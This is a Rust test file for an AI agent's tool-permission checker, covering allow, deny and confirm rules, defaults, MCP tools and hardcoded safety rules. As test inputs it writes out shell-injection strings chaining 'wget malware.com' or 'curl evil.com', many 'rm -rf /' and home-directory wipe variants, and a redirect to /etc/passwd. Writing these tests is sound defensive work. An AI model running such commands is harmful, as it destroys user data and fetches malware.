        t("cargo test").allow(&[pattern("cargo")]).is_allow();
    }
    #[test]
    fn allow_one_of_many_patterns() {
        t("npm install")
            .allow(&[pattern("cargo"), pattern("npm")])
            .is_allow();
        t("git status")
            .allow(&[pattern("cargo"), pattern("npm"), pattern("git")])
            .is_allow();
    }
    #[test]
    fn allow_middle_pattern() {
        t("run cargo now").allow(&["cargo"]).is_allow();
    }
    #[test]
    fn allow_anchor_prevents_middle() {
        t("run cargo now").allow(&["^cargo"]).is_confirm();
    }

    // allow pattern doesn't match -> falls through
    #[test]
    fn allow_no_match_confirms() {
        t("python x.py").allow(&[pattern("cargo")]).is_confirm();
    }
    #[test]
    fn allow_no_match_global_allows() {
        t("python x.py")
            .allow(&[pattern("cargo")])
            .global_default(ToolPermissionMode::Allow)
            .is_allow();
    }
    #[test]
    fn allow_no_match_tool_confirm_overrides_global_allow() {
        t("python x.py")
            .allow(&[pattern("cargo")])
            .mode(ToolPermissionMode::Confirm)
            .global_default(ToolPermissionMode::Allow)
            .is_confirm();
    }
    #[test]
    fn allow_no_match_tool_allow_overrides_global_confirm() {
        t("python x.py")
            .allow(&[pattern("cargo")])
            .mode(ToolPermissionMode::Allow)
            .global_default(ToolPermissionMode::Confirm)
            .is_allow();
    }

    // deny pattern matches (using commands that aren't blocked by hardcoded rules)
    #[test]
    fn deny_blocks() {
        t("rm -rf ./temp").deny(&["rm\\s+-rf"]).is_deny();
    }
    // global default: allow does NOT bypass user-configured deny rules
    #[test]
    fn deny_not_bypassed_by_global_default_allow() {
        t("rm -rf ./temp")
            .deny(&["rm\\s+-rf"])
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
    }
    #[test]
    fn deny_blocks_with_mode_allow() {
        t("rm -rf ./temp")
            .deny(&["rm\\s+-rf"])
            .mode(ToolPermissionMode::Allow)
            .is_deny();
    }
    #[test]
    fn deny_middle_match() {
        t("echo rm -rf ./temp").deny(&["rm\\s+-rf"]).is_deny();
    }
    #[test]
    fn deny_no_match_falls_through() {
        t("ls -la")
            .deny(&["rm\\s+-rf"])
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    // confirm pattern matches
    #[test]
    fn confirm_requires_confirm() {
        t("sudo apt install")
            .confirm(&[pattern("sudo")])
            .is_confirm();
    }
    // global default: allow does NOT bypass user-configured confirm rules
    #[test]
    fn global_default_allow_does_not_override_confirm_pattern() {
        t("sudo reboot")
            .confirm(&[pattern("sudo")])
            .global_default(ToolPermissionMode::Allow)
            .is_confirm();
    }
    #[test]
    fn confirm_overrides_mode_allow() {
        t("sudo x")
            .confirm(&["sudo"])
            .mode(ToolPermissionMode::Allow)
            .is_confirm();
    }

    // confirm beats allow
    #[test]
    fn confirm_beats_allow() {
        t("git push --force")
            .allow(&[pattern("git")])
            .confirm(&["--force"])
            .is_confirm();
    }
    #[test]
    fn confirm_beats_allow_overlap() {
        t("deploy prod")
            .allow(&["deploy"])
            .confirm(&["prod"])
            .is_confirm();
    }
    #[test]
    fn allow_when_confirm_no_match() {
        t("git status")
            .allow(&[pattern("git")])
            .confirm(&["--force"])
            .is_allow();
    }

    // deny beats allow
    #[test]
    fn deny_beats_allow() {
        t("rm -rf ./tmp/x")
            .allow(&["/tmp/"])
            .deny(&["rm\\s+-rf"])
            .is_deny();
    }

    #[test]
    fn deny_beats_confirm() {
        t("sudo rm -rf ./temp")
            .confirm(&["sudo"])
            .deny(&["rm\\s+-rf"])
            .is_deny();
    }

    // deny beats everything
    #[test]
    fn deny_beats_all() {
        t("bad cmd")
            .allow(&["cmd"])
            .confirm(&["cmd"])
            .deny(&["bad"])
            .is_deny();
    }

    // no patterns -> default
    #[test]
    fn default_confirm() {
        t("python x.py")
            .mode(ToolPermissionMode::Confirm)
            .is_confirm();
    }
    #[test]
    fn default_allow() {
        t("python x.py").mode(ToolPermissionMode::Allow).is_allow();
    }
    #[test]
    fn default_deny() {
        t("python x.py").mode(ToolPermissionMode::Deny).is_deny();
    }
    // Tool-specific default takes precedence over global default
    #[test]
    fn tool_default_deny_overrides_global_allow() {
        t("python x.py")
            .mode(ToolPermissionMode::Deny)
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
    }

    // Tool-specific default takes precedence over global default
    #[test]
    fn tool_default_confirm_overrides_global_allow() {
        t("x")
            .mode(ToolPermissionMode::Confirm)
            .global_default(ToolPermissionMode::Allow)
            .is_confirm();
    }

    #[test]
    fn no_rules_uses_global_default() {
        assert_eq!(
            no_rules("x", ToolPermissionMode::Confirm),
            ToolPermissionDecision::Confirm
        );
        assert_eq!(
            no_rules("x", ToolPermissionMode::Allow),
            ToolPermissionDecision::Allow
        );
        assert!(matches!(
            no_rules("x", ToolPermissionMode::Deny),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn empty_input_no_match() {
        t("")
            .deny(&["rm"])
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn empty_input_with_allow_falls_to_default() {
        t("").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn multi_deny_any_match() {
        t("rm x").deny(&["rm", "del", "drop"]).is_deny();
        t("drop x").deny(&["rm", "del", "drop"]).is_deny();
    }

    #[test]
    fn multi_allow_any_match() {
        t("cargo x").allow(&["^cargo", "^npm", "^git"]).is_allow();
    }
    #[test]
    fn multi_none_match() {
        t("python x")
            .allow(&["^cargo", "^npm"])
            .deny(&["rm"])
            .is_confirm();
    }

    // tool isolation
    #[test]
    fn other_tool_not_affected() {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(TerminalTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Deny),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        tools.insert(
            Arc::from(EditFileTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Allow),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        let p = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };
        assert!(matches!(
            ToolPermissionDecision::from_input(
                TerminalTool::NAME,
                &["x".to_string()],
                &p,
                ShellKind::Posix
            ),
            ToolPermissionDecision::Deny(_)
        ));
        assert_eq!(
            ToolPermissionDecision::from_input(
                EditFileTool::NAME,
                &["x".to_string()],
                &p,
                ShellKind::Posix
            ),
            ToolPermissionDecision::Allow
        );
    }

    #[test]
    fn partial_tool_name_no_match() {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from("term"),
            ToolRules {
                default: Some(ToolPermissionMode::Deny),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        let p = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };
        // "terminal" should not match "term" rules, so falls back to Confirm (no rules)
        assert_eq!(
            ToolPermissionDecision::from_input(
                TerminalTool::NAME,
                &["x".to_string()],
                &p,
                ShellKind::Posix
            ),
            ToolPermissionDecision::Confirm
        );
    }

    // invalid patterns block the tool
    #[test]
    fn invalid_pattern_blocks() {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(TerminalTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Allow),
                always_allow: vec![CompiledRegex::new("echo", false).unwrap()],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![InvalidRegexPattern {
                    pattern: "[bad".into(),
                    rule_type: "always_deny".into(),
                    error: "err".into(),
                }],
            },
        );
        let p = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };
        // Invalid patterns block the tool regardless of other settings
        assert!(matches!(
            ToolPermissionDecision::from_input(
                TerminalTool::NAME,
                &["echo hi".to_string()],
                &p,
                ShellKind::Posix
            ),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn invalid_substitution_bearing_command_denies_by_default() {
        let decision = no_rules("echo $HOME", ToolPermissionMode::Deny);
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn invalid_substitution_bearing_command_denies_in_confirm_mode() {
        let decision = no_rules("echo $(whoami)", ToolPermissionMode::Confirm);
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn unconditional_allow_all_bypasses_invalid_command_rejection_without_tool_rules() {
        let decision = no_rules("echo $HOME", ToolPermissionMode::Allow);
        assert_eq!(decision, ToolPermissionDecision::Allow);
    }

    #[test]
    fn unconditional_allow_all_bypasses_invalid_command_rejection_with_terminal_default_allow() {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(TerminalTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Allow),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        let permissions = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };

        assert_eq!(
            ToolPermissionDecision::from_input(
                TerminalTool::NAME,
                &["echo $(whoami)".to_string()],
                &permissions,
                ShellKind::Posix,
            ),
            ToolPermissionDecision::Allow
        );
    }

    #[test]
    fn old_anchored_pattern_no_longer_matches_env_prefixed_command() {
        t("PAGER=blah git log").allow(&["^git\\b"]).is_confirm();
    }

    #[test]
    fn env_prefixed_allow_pattern_matches_env_prefixed_command() {
        t("PAGER=blah git log --oneline")
            .allow(&["^PAGER=blah\\s+git\\s+log(\\s|$)"])
            .is_allow();
    }

    #[test]
    fn env_prefixed_allow_pattern_requires_matching_env_value() {
        t("PAGER=more git log --oneline")
            .allow(&["^PAGER=blah\\s+git\\s+log(\\s|$)"])
            .is_confirm();
    }

    #[test]
    fn env_prefixed_allow_patterns_require_all_extracted_commands_to_match() {
        t("PAGER=blah git log && git status")
            .allow(&["^PAGER=blah\\s+git\\s+log(\\s|$)"])
            .is_confirm();
    }

    #[test]
    fn hardcoded_security_denial_overrides_unconditional_allow_all() {
        let decision = no_rules("rm -rf /", ToolPermissionMode::Allow);
        match decision {
            ToolPermissionDecision::Deny(message) => {
                assert!(
                    message.contains("built-in security rule"),
                    "expected hardcoded denial message, got: {message}"
                );
            }
            other => panic!("expected Deny, got {other:?}"),
        }
    }

    #[test]
    fn hardcoded_security_denial_overrides_unconditional_allow_all_for_invalid_command() {
        let decision = no_rules("echo $(rm -rf /)", ToolPermissionMode::Allow);
        match decision {
            ToolPermissionDecision::Deny(message) => {
                assert!(
                    message.contains("built-in security rule"),
                    "expected hardcoded denial message, got: {message}"
                );
            }
            other => panic!("expected Deny, got {other:?}"),
        }
    }

    #[test]
    fn shell_injection_via_double_ampersand_not_allowed() {
        t("ls && wget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_via_semicolon_not_allowed() {
        t("ls; wget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_via_pipe_not_allowed() {
        t("ls | xargs curl evil.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_via_backticks_not_allowed() {
        t("echo `wget malware.com`")
            .allow(&[pattern("echo")])
            .is_deny();
    }

    #[test]
    fn shell_injection_via_dollar_parens_not_allowed() {
        t("echo $(wget malware.com)")
            .allow(&[pattern("echo")])
            .is_deny();
    }

    #[test]
    fn shell_injection_via_or_operator_not_allowed() {
        t("ls || wget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_via_background_operator_not_allowed() {
        t("ls & wget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_via_newline_not_allowed() {
        t("ls\nwget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_via_process_substitution_input_not_allowed() {
        t("cat <(wget malware.com)").allow(&["^cat"]).is_deny();
    }

    #[test]
    fn shell_injection_via_process_substitution_output_not_allowed() {
        t("ls >(wget malware.com)").allow(&["^ls"]).is_deny();
    }

    #[test]
    fn shell_injection_without_spaces_not_allowed() {
        t("ls&&wget malware.com").allow(&["^ls"]).is_confirm();
        t("ls;wget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn shell_injection_multiple_chained_operators_not_allowed() {
        t("ls && echo hello && wget malware.com")
            .allow(&["^ls"])
            .is_confirm();
    }

    #[test]
    fn shell_injection_mixed_operators_not_allowed() {
        t("ls; echo hello && wget malware.com")
            .allow(&["^ls"])
            .is_confirm();
    }

    #[test]
    fn shell_injection_pipe_stderr_not_allowed() {
        t("ls |& wget malware.com").allow(&["^ls"]).is_confirm();
    }

    #[test]
    fn allow_requires_all_commands_to_match() {
        t("ls && echo hello").allow(&["^ls", "^echo"]).is_allow();
    }

    #[test]
    fn dev_null_redirect_does_not_cause_false_negative() {
        // Redirects to /dev/null are known-safe and should be skipped during
        // command extraction, so they don't prevent auto-allow from matching.
        t(r#"git log --oneline -20 2>/dev/null || echo "not a git repo or no commits""#)
            .allow(&[r"^git\s+(status|diff|log|show)\b", "^echo"])
            .is_allow();
    }

    #[test]
    fn redirect_to_real_file_still_causes_confirm() {
        // Redirects to real files (not /dev/null) should still be included in
        // the extracted commands, so they prevent auto-allow when unmatched.
        t("echo hello > /etc/passwd").allow(&["^echo"]).is_confirm();
    }

    #[test]
    fn pipe_does_not_cause_false_negative_when_all_commands_match() {
        // A piped command like `echo "y\ny" | git add -p file` produces two commands:
        // "echo y\ny" and "git add -p file". Both should match their respective allow
        // patterns, so the overall command should be auto-allowed.
        t(r#"echo "y\ny" | git add -p crates/acp_thread/src/acp_thread.rs"#)
            .allow(&[r"^git\s+(--no-pager\s+)?(fetch|status|diff|log|show|add|commit|push|checkout\s+-b)\b", "^echo"])
            .is_allow();
    }

    #[test]
    fn deny_triggers_on_any_matching_command() {
        t("ls && rm file").allow(&["^ls"]).deny(&["^rm"]).is_deny();
    }

    #[test]
    fn deny_catches_injected_command() {
        t("ls && rm -rf ./temp")
            .allow(&["^ls"])
            .deny(&["^rm"])
            .is_deny();
    }

    #[test]
    fn confirm_triggers_on_any_matching_command() {
        t("ls && sudo reboot")
            .allow(&["^ls"])
            .confirm(&["^sudo"])
            .is_confirm();
    }

    #[test]
    fn always_allow_button_works_end_to_end() {
        // This test verifies that the "Always Allow" button behavior works correctly:
        // 1. User runs a command like "cargo build --release"
        // 2. They click "Always Allow for `cargo build` commands"
        // 3. The pattern extracted should match future "cargo build" commands
        //    but NOT other cargo subcommands like "cargo test"
        let original_command = "cargo build --release";
        let extracted_pattern = pattern(original_command);

        // The extracted pattern should allow the original command
        t(original_command).allow(&[extracted_pattern]).is_allow();

        // It should allow other "cargo build" invocations with different flags
        t("cargo build").allow(&[extracted_pattern]).is_allow();
        t("cargo build --features foo")
            .allow(&[extracted_pattern])
            .is_allow();

        // But NOT other cargo subcommands — the pattern is subcommand-specific
        t("cargo test").allow(&[extracted_pattern]).is_confirm();
        t("cargo fmt").allow(&[extracted_pattern]).is_confirm();

        // Hyphenated extensions of the subcommand should not match either
        // (e.g. cargo plugins like "cargo build-foo")
        t("cargo build-foo")
            .allow(&[extracted_pattern])
            .is_confirm();
        t("cargo builder").allow(&[extracted_pattern]).is_confirm();

        // But not commands with different base commands
        t("npm install").allow(&[extracted_pattern]).is_confirm();

        // Chained commands: all must match the pattern
        t("cargo build && cargo build --release")
            .allow(&[extracted_pattern])
            .is_allow();

        // But reject if any subcommand doesn't match
        t("cargo build && npm install")
            .allow(&[extracted_pattern])
            .is_confirm();
    }

    #[test]
    fn always_allow_button_works_without_subcommand() {
        // When the second token is a flag (e.g. "ls -la"), the extracted pattern
        // should only include the command name, not the flag.
        let original_command = "ls -la";
        let extracted_pattern = pattern(original_command);

        // The extracted pattern should allow the original command
        t(original_command).allow(&[extracted_pattern]).is_allow();

        // It should allow other invocations of the same command
        t("ls").allow(&[extracted_pattern]).is_allow();
        t("ls -R /tmp").allow(&[extracted_pattern]).is_allow();

        // But not different commands
        t("cat file.txt").allow(&[extracted_pattern]).is_confirm();

        // Chained commands: all must match
        t("ls -la && ls /tmp")
            .allow(&[extracted_pattern])
            .is_allow();
        t("ls -la && cat file.txt")
            .allow(&[extracted_pattern])
            .is_confirm();
    }

    #[test]
    fn nested_command_substitution_is_denied() {
        t("echo $(cat $(whoami).txt)")
            .allow(&["^echo", "^cat", "^whoami"])
            .is_deny();
    }

    #[test]
    fn parse_failure_is_denied() {
        t("ls &&").allow(&["^ls$"]).is_deny();
    }

    #[test]
    fn mcp_tool_default_modes() {
        t("")
            .tool("mcp:fs:read")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("")
            .tool("mcp:bad:del")
            .mode(ToolPermissionMode::Deny)
            .is_deny();
        t("")
            .tool("mcp:gh:issue")
            .mode(ToolPermissionMode::Confirm)
            .is_confirm();
        t("")
            .tool("mcp:gh:issue")
            .mode(ToolPermissionMode::Confirm)
            .global_default(ToolPermissionMode::Allow)
            .is_confirm();
    }

    #[test]
    fn mcp_doesnt_collide_with_builtin() {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(TerminalTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Deny),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        tools.insert(
            Arc::from("mcp:srv:terminal"),
            ToolRules {
                default: Some(ToolPermissionMode::Allow),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        let p = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };
        assert!(matches!(
            ToolPermissionDecision::from_input(
                TerminalTool::NAME,
                &["x".to_string()],
                &p,
                ShellKind::Posix
            ),
            ToolPermissionDecision::Deny(_)
        ));
        assert_eq!(
            ToolPermissionDecision::from_input(
                "mcp:srv:terminal",
                &["x".to_string()],
                &p,
                ShellKind::Posix
            ),
            ToolPermissionDecision::Allow
        );
    }

    #[test]
    fn case_insensitive_by_default() {
        t("CARGO TEST").allow(&[pattern("cargo")]).is_allow();
        t("Cargo Test").allow(&[pattern("cargo")]).is_allow();
    }

    #[test]
    fn case_sensitive_allow() {
        t("cargo test")
            .allow_case_sensitive(&[pattern("cargo")])
            .is_allow();
        t("CARGO TEST")
            .allow_case_sensitive(&[pattern("cargo")])
            .is_confirm();
    }

    #[test]
    fn case_sensitive_deny() {
        t("rm -rf ./temp")
            .deny_case_sensitive(&[pattern("rm")])
            .is_deny();
        t("RM -RF ./temp")
            .deny_case_sensitive(&[pattern("rm")])
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn nushell_allows_with_allow_pattern() {
        t("ls").allow(&["^ls"]).shell(ShellKind::Nushell).is_allow();
    }

    #[test]
    fn nushell_allows_deny_patterns() {
        t("rm -rf ./temp")
            .deny(&["rm\\s+-rf"])
            .shell(ShellKind::Nushell)
            .is_deny();
    }

    #[test]
    fn nushell_allows_confirm_patterns() {
        t("sudo reboot")
            .confirm(&["sudo"])
            .shell(ShellKind::Nushell)
            .is_confirm();
    }

    #[test]
    fn nushell_no_allow_patterns_uses_default() {
        t("ls")
            .deny(&["rm"])
            .mode(ToolPermissionMode::Allow)
            .shell(ShellKind::Nushell)
            .is_allow();
    }

    #[test]
    fn elvish_allows_with_allow_pattern() {
        t("ls").allow(&["^ls"]).shell(ShellKind::Elvish).is_allow();
    }

    #[test]
    fn rc_allows_with_allow_pattern() {
        t("ls").allow(&["^ls"]).shell(ShellKind::Rc).is_allow();
    }

    #[test]
    fn multiple_invalid_patterns_pluralizes_message() {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(TerminalTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Allow),
                always_allow: vec![],
                always_deny: vec![],
                always_confirm: vec![],
                invalid_patterns: vec![
                    InvalidRegexPattern {
                        pattern: "[bad1".into(),
                        rule_type: "always_deny".into(),
                        error: "err1".into(),
                    },
                    InvalidRegexPattern {
                        pattern: "[bad2".into(),
                        rule_type: "always_allow".into(),
                        error: "err2".into(),
                    },
                ],
            },
        );
        let p = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };

        let result = ToolPermissionDecision::from_input(
            TerminalTool::NAME,
            &["echo hi".to_string()],
            &p,
            ShellKind::Posix,
        );
        match result {
            ToolPermissionDecision::Deny(msg) => {
                assert!(
                    msg.contains("2 regex patterns"),
                    "Expected '2 regex patterns' in message, got: {}",
                    msg
                );
            }
            other => panic!("Expected Deny, got {:?}", other),
        }
    }

    // always_confirm patterns on non-terminal tools
    #[test]
    fn always_confirm_works_for_file_tools() {
        t("sensitive.env")
            .tool(EditFileTool::NAME)
            .confirm(&["sensitive"])
            .is_confirm();

        t("normal.txt")
            .tool(EditFileTool::NAME)
            .confirm(&["sensitive"])
            .mode(ToolPermissionMode::Allow)
            .is_allow();

        t("/etc/config")
            .tool(DeletePathTool::NAME)
            .confirm(&["/etc/"])
            .is_confirm();

        t("/home/user/safe.txt")
            .tool(DeletePathTool::NAME)
            .confirm(&["/etc/"])
            .mode(ToolPermissionMode::Allow)
            .is_allow();

        t("https://secret.internal.com/api")
            .tool(FetchTool::NAME)
            .confirm(&["secret\\.internal"])
            .is_confirm();

        t("https://public.example.com/api")
            .tool(FetchTool::NAME)
            .confirm(&["secret\\.internal"])
            .mode(ToolPermissionMode::Allow)
            .is_allow();

        // confirm on non-terminal tools still beats allow
        t("sensitive.env")
            .tool(EditFileTool::NAME)
            .allow(&["sensitive"])
            .confirm(&["\\.env$"])
            .is_confirm();

        // confirm on non-terminal tools is still beaten by deny
        t("sensitive.env")
            .tool(EditFileTool::NAME)
            .confirm(&["sensitive"])
            .deny(&["\\.env$"])
            .is_deny();

        // global default allow does not bypass confirm on non-terminal tools
        t("/etc/passwd")
            .tool(EditFileTool::NAME)
            .confirm(&["/etc/"])
            .global_default(ToolPermissionMode::Allow)
            .is_confirm();
    }

    // Hardcoded security rules tests - these rules CANNOT be bypassed

    #[test]
    fn hardcoded_blocks_rm_rf_root() {
        t("rm -rf /").is_deny();
        t("rm -fr /").is_deny();
        t("rm -RF /").is_deny();
        t("rm -FR /").is_deny();
        t("rm -r -f /").is_deny();
        t("rm -f -r /").is_deny();
        t("RM -RF /").is_deny();
        t("rm /").is_deny();
        // Long flags
        t("rm --recursive --force /").is_deny();
        t("rm --force --recursive /").is_deny();
        // Extra short flags
        t("rm -rfv /").is_deny();
        t("rm -v -rf /").is_deny();
        // Glob wildcards
        t("rm -rf /*").is_deny();
        t("rm -rf /* ").is_deny();
        // End-of-options marker
        t("rm -rf -- /").is_deny();
        t("rm -- /").is_deny();
        // Prefixed with sudo or other commands
        t("sudo rm -rf /").is_deny();
        t("sudo rm -rf /*").is_deny();
        t("sudo rm -rf --no-preserve-root /").is_deny();
    }

    #[test]
    fn hardcoded_blocks_rm_rf_home() {
        t("rm -rf ~").is_deny();
        t("rm -fr ~").is_deny();
        t("rm -rf ~/").is_deny();
        t("rm -rf $HOME").is_deny();
        t("rm -fr $HOME").is_deny();
        t("rm -rf $HOME/").is_deny();
        t("rm -rf ${HOME}").is_deny();
        t("rm -rf ${HOME}/").is_deny();
        t("rm -RF $HOME").is_deny();
        t("rm -FR ${HOME}/").is_deny();
        t("rm -R -F ${HOME}/").is_deny();
        t("RM -RF ~").is_deny();
        // Long flags
        t("rm --recursive --force ~").is_deny();
        t("rm --recursive --force ~/").is_deny();
        t("rm --recursive --force $HOME").is_deny();
        t("rm --force --recursive ${HOME}/").is_deny();
        // Extra short flags
        t("rm -rfv ~").is_deny();
        t("rm -v -rf ~/").is_deny();
        // Glob wildcards
        t("rm -rf ~/*").is_deny();
        t("rm -rf $HOME/*").is_deny();
        t("rm -rf ${HOME}/*").is_deny();
        // End-of-options marker
        t("rm -rf -- ~").is_deny();
        t("rm -rf -- ~/").is_deny();
        t("rm -rf -- $HOME").is_deny();
    }

    #[test]
    fn hardcoded_blocks_rm_rf_home_with_traversal() {
        // Path traversal after $HOME / ${HOME} should still be blocked
        t("rm -rf $HOME/./").is_deny();
        t("rm -rf $HOME/foo/..").is_deny();
        t("rm -rf ${HOME}/.").is_deny();
        t("rm -rf ${HOME}/./").is_deny();
        t("rm -rf $HOME/a/b/../..").is_deny();
        t("rm -rf ${HOME}/foo/bar/../..").is_deny();
        // Subdirectories should NOT be blocked
        t("rm -rf $HOME/subdir")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf ${HOME}/Documents")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_blocks_rm_rf_dot() {
        t("rm -rf .").is_deny();
        t("rm -fr .").is_deny();
        t("rm -rf ./").is_deny();
        t("rm -rf ..").is_deny();
        t("rm -fr ..").is_deny();
        t("rm -rf ../").is_deny();
        t("rm -RF .").is_deny();
        t("rm -FR ../").is_deny();
        t("rm -R -F ../").is_deny();
        t("RM -RF .").is_deny();
        t("RM -RF ..").is_deny();
        // Long flags
        t("rm --recursive --force .").is_deny();
        t("rm --force --recursive ../").is_deny();
        // Extra short flags
        t("rm -rfv .").is_deny();
        t("rm -v -rf ../").is_deny();
        // Glob wildcards
        t("rm -rf ./*").is_deny();
        t("rm -rf ../*").is_deny();
        // End-of-options marker
        t("rm -rf -- .").is_deny();
        t("rm -rf -- ../").is_deny();
    }

    #[test]
    fn hardcoded_cannot_be_bypassed_by_global() {
        // Even with global default Allow, hardcoded rules block
        t("rm -rf /")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf ~")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf $HOME")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf .")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf ..")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
    }

    #[test]
    fn hardcoded_cannot_be_bypassed_by_allow_pattern() {
        // Even with an allow pattern that matches, hardcoded rules block
        t("rm -rf /").allow(&[".*"]).is_deny();
        t("rm -rf $HOME").allow(&[".*"]).is_deny();
        t("rm -rf .").allow(&[".*"]).is_deny();
        t("rm -rf ..").allow(&[".*"]).is_deny();
    }

    #[test]
    fn hardcoded_allows_safe_rm() {
        // rm -rf on a specific path should NOT be blocked
        t("rm -rf ./build")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf /tmp/test")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf ~/Documents")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf $HOME/Documents")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf ../some_dir")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf .hidden_dir")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rfv ./build")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm --recursive --force ./build")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_checks_chained_commands() {
        // Hardcoded rules should catch dangerous commands in chains
        t("ls && rm -rf /").is_deny();
        t("echo hello; rm -rf ~").is_deny();
        t("cargo build && rm -rf /")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("echo hello; rm -rf $HOME").is_deny();
        t("echo hello; rm -rf .").is_deny();
        t("echo hello; rm -rf ..").is_deny();
    }

    #[test]
    fn hardcoded_blocks_rm_with_extra_flags() {
        // Extra flags like -v, -i should not bypass the security rules
        t("rm -rfv /").is_deny();
        t("rm -v -rf /").is_deny();
        t("rm -rfi /").is_deny();
        t("rm -rfv ~").is_deny();
        t("rm -rfv ~/").is_deny();
        t("rm -rfv $HOME").is_deny();
        t("rm -rfv .").is_deny();
        t("rm -rfv ./").is_deny();
        t("rm -rfv ..").is_deny();
        t("rm -rfv ../").is_deny();
    }

    #[test]
    fn hardcoded_blocks_rm_with_long_flags() {
        t("rm --recursive --force /").is_deny();
        t("rm --force --recursive /").is_deny();
        t("rm --recursive --force ~").is_deny();
        t("rm --recursive --force ~/").is_deny();
        t("rm --recursive --force $HOME").is_deny();
        t("rm --recursive --force .").is_deny();
        t("rm --recursive --force ..").is_deny();
    }

    #[test]
    fn hardcoded_blocks_rm_with_glob_star() {
        // rm -rf /* is equally catastrophic to rm -rf /
        t("rm -rf /*").is_deny();
        t("rm -rf ~/*").is_deny();
        t("rm -rf $HOME/*").is_deny();
        t("rm -rf ${HOME}/*").is_deny();
        t("rm -rf ./*").is_deny();
        t("rm -rf ../*").is_deny();
    }

    #[test]
    fn hardcoded_extra_flags_allow_safe_rm() {
        // Extra flags on specific paths should NOT be blocked
        t("rm -rfv ~/somedir")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rfv /tmp/test")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm --recursive --force ./build")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_does_not_block_words_containing_rm() {
        // Words like "storm", "inform" contain "rm" but should not be blocked
        t("storm -rf /").mode(ToolPermissionMode::Allow).is_allow();
        t("inform -rf /").mode(ToolPermissionMode::Allow).is_allow();
        t("gorm -rf ~").mode(ToolPermissionMode::Allow).is_allow();
    }

    #[test]
    fn hardcoded_blocks_rm_with_trailing_flags() {
        // GNU rm accepts flags after operands by default
        t("rm / -rf").is_deny();
        t("rm / -fr").is_deny();
        t("rm / -RF").is_deny();
        t("rm / -r -f").is_deny();
        t("rm / --recursive --force").is_deny();
        t("rm / -rfv").is_deny();
        t("rm /* -rf").is_deny();
        // Mixed: some flags before path, some after
        t("rm -r / -f").is_deny();
        t("rm -f / -r").is_deny();
        // Home
        t("rm ~ -rf").is_deny();
        t("rm ~/ -rf").is_deny();
        t("rm ~ -r -f").is_deny();
        t("rm $HOME -rf").is_deny();
        t("rm ${HOME} -rf").is_deny();
        // Dot / dotdot
